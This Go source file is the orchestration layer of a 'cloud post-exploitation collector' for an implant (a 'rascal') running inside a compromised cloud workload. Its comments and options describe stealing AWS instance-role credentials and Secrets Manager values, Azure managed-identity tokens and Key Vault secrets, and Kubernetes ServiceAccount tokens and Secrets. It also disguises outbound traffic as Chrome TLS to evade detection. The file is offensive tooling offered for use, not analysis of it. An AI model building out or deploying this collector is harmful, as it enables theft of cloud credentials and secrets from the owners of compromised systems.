// Package cloud is the cloud post-exploitation collector (blueprint Sprint 6.3).
// It runs on a rascal that has landed inside a cloud workload and harvests the
// ambient identity and secrets that workload can reach — WITHOUT shelling out to
// kubectl / aws-cli / az (none of which are assumed present on the target). Every
// call is go-native HTTP:
//
//   - AWS:   the Instance Metadata Service (IMDSv2) yields the attached role's
//     temporary credentials + the instance identity. Those creds are then
//     used with SigV4-signed calls to STS (GetCallerIdentity — "whose creds
//     are these, really") and Secrets Manager (enumerate secret names, and
//     optionally pull values).
//   - Azure: the IMDS identity endpoint yields a managed-identity OAuth2 bearer
//     token + instance/compute metadata. Given a Key Vault URL, the token
//     enumerates (and optionally reads) that vault's secrets.
//   - K8s:   the in-cluster ServiceAccount token + CA are read from the projected
//     volume; the API server is queried read-only (version, self-permissions
//     via SelfSubjectRulesReview, namespaces, and Secrets the SA can list).
//
// OPSEC / honesty:
//   - Enumeration is READ-ONLY by default. Pulling secret *values* (AWS --secrets,
//     Azure Key Vault reads) and any mutating action are explicit, gated opt-ins
//     that the caller must ask for — they are loud and appear in cloud audit trails
//     (CloudTrail, Azure Activity/KeyVault diagnostics, K8s audit).
//   - IMDS is PLAIN HTTP to a link-local address (169.254.169.254) — TLS/uTLS does
//     not apply there. K8s API uses the cluster CA (pinned from the SA volume), not
//     a Chrome fingerprint. External control-plane egress (STS/SecretsManager/Key
//     Vault) goes through the shared uTLS RoundTripper so it blends as Chrome TLS.
//   - Rest-gaps are documented per method rather than silently skipped.
package cloud

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"time"
)

// Platform identifies a cloud environment the rascal may be running in.
type Platform string

const (
	PlatformAWS   Platform = "aws"
	PlatformAzure Platform = "azure"
	PlatformK8s   Platform = "k8s"
)

// Options controls an enumeration run.
type Options struct {
	// Platform selectors. If none are set, every platform whose local markers
	// are present is probed (see Detect).
	AWS   bool
	Azure bool
	K8s   bool

	// Loud / active opt-ins (default off — read-only enumeration otherwise):
	DumpSecrets bool   // AWS: fetch Secrets Manager VALUES (not just names). Loud.
	KeyVaultURL string // Azure: enumerate this Key Vault (e.g. https://kv.vault.azure.net). Values pulled only with DumpSecrets.
	Region      string // AWS region override (else inferred from IMDS identity)

	// Timeout bounds the whole run (0 → defaultTimeout).
	Timeout time.Duration

	// httpClient/endpoints are injection seams for tests; production uses the
	// real link-local / in-cluster endpoints and the uTLS egress client.
	metaClient   *http.Client // for IMDS / in-cluster metadata (plain or CA-pinned)
	egressClient *http.Client // for external control-plane APIs (uTLS)
	imdsAWSBase  string       // override AWS IMDS base (tests)
	imdsAzBase   string       // override Azure IMDS base (tests)
	stsBase      string       // override STS endpoint (tests)
	smBase       string       // override Secrets Manager endpoint (tests)
	k8sAPIBase   string       // override K8s API base (tests)
	k8sClient    *http.Client // override K8s API client (tests; prod builds a CA-pinned client)
	saDir        string       // override ServiceAccount projected-volume dir (tests)
}

const defaultTimeout = 30 * time.Second

// Report is the aggregated result of an enumeration run.
type Report struct {
	Detected []Platform   `json:"detected"`
	AWS      *AWSReport   `json:"aws,omitempty"`
	Azure    *AzureReport `json:"azure,omitempty"`
	K8s      *K8sReport   `json:"k8s,omitempty"`
	// Errors collects per-platform soft failures (a platform marker was present
	// but a call failed) so a partial run is still honestly reported.
	Errors []string `json:"errors,omitempty"`
}

// Detect reports which cloud platforms have local markers on this host. It only
// inspects the local filesystem / environment — it sends no packets.
func Detect(opts Options) []Platform {
	var out []Platform
	if awsPresent(opts) {
		out = append(out, PlatformAWS)
	}
	if azurePresent(opts) {
		out = append(out, PlatformAzure)
	}
	if k8sPresent(opts) {
		out = append(out, PlatformK8s)
	}
	return out
}

// Enumerate probes the selected (or all detected) platforms and returns an
// aggregated report. It never panics on a single platform's failure — those are
// captured in Report.Errors.
func Enumerate(ctx context.Context, opts Options) (*Report, error) {
	if opts.Timeout <= 0 {
		opts.Timeout = defaultTimeout
	}
	ctx, cancel := context.WithTimeout(ctx, opts.Timeout)
	defer cancel()

	if opts.metaClient == nil {
		// IMDS wants a short timeout: on a non-cloud host the link-local address
		// black-holes, and we must not hang the whole run on it.
		opts.metaClient = &http.Client{Timeout: 5 * time.Second}
	}

	// If no explicit platform was requested, probe everything we can see.
	explicit := opts.AWS || opts.Azure || opts.K8s
	rep := &Report{}
	want := func(p Platform, sel bool) bool {
		if explicit {
			return sel
		}
		return contains(Detect(opts), p)
	}

	if want(PlatformAWS, opts.AWS) {
		rep.Detected = append(rep.Detected, PlatformAWS)
		r, err := enumerateAWS(ctx, opts)
		if err != nil {
			rep.Errors = append(rep.Errors, "aws: "+err.Error())
		}
		rep.AWS = r
	}
	if want(PlatformAzure, opts.Azure) {
		rep.Detected = append(rep.Detected, PlatformAzure)
		r, err := enumerateAzure(ctx, opts)
		if err != nil {
			rep.Errors = append(rep.Errors, "azure: "+err.Error())
		}
		rep.Azure = r
	}
	if want(PlatformK8s, opts.K8s) {
		rep.Detected = append(rep.Detected, PlatformK8s)
		r, err := enumerateK8s(ctx, opts)
		if err != nil {
			rep.Errors = append(rep.Errors, "k8s: "+err.Error())
		}
		rep.K8s = r
	}

	if len(rep.Detected) == 0 {
		return rep, fmt.Errorf("no cloud platform detected (no IMDS/ServiceAccount markers, and none forced)")
	}
	return rep, nil
}

// String renders a human-readable summary of the report.
func (r *Report) String() string {
	var b strings.Builder
	if len(r.Detected) == 0 {
		return "No cloud platform detected (no AWS/Azure IMDS reachable, no in-cluster ServiceAccount)."
	}
	fmt.Fprintf(&b, "Cloud post-exploitation (detected: %s)\n", joinPlatforms(r.Detected))
	if r.AWS != nil {
		b.WriteString("\n== AWS ==\n")
		b.WriteString(r.AWS.String())
	}
	if r.Azure != nil {
		b.WriteString("\n== Azure ==\n")
		b.WriteString(r.Azure.String())
	}
	if r.K8s != nil {
		b.WriteString("\n== Kubernetes ==\n")
		b.WriteString(r.K8s.String())
	}
	if len(r.Errors) > 0 {
		b.WriteString("\nErrors:\n")
		for _, e := range r.Errors {
			fmt.Fprintf(&b, "  - %s\n", e)
		}
	}
	return b.String()
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if v != "" {
			return v
		}
	}
	return ""
}

func contains(ps []Platform, p Platform) bool {
	for _, x := range ps {
		if x == p {
			return true
		}
	}
	return false
}

func joinPlatforms(ps []Platform) string {
	parts := make([]string, len(ps))
	for i, p := range ps {
		parts[i] = string(p)
	}
	return strings.Join(parts, ", ")
}
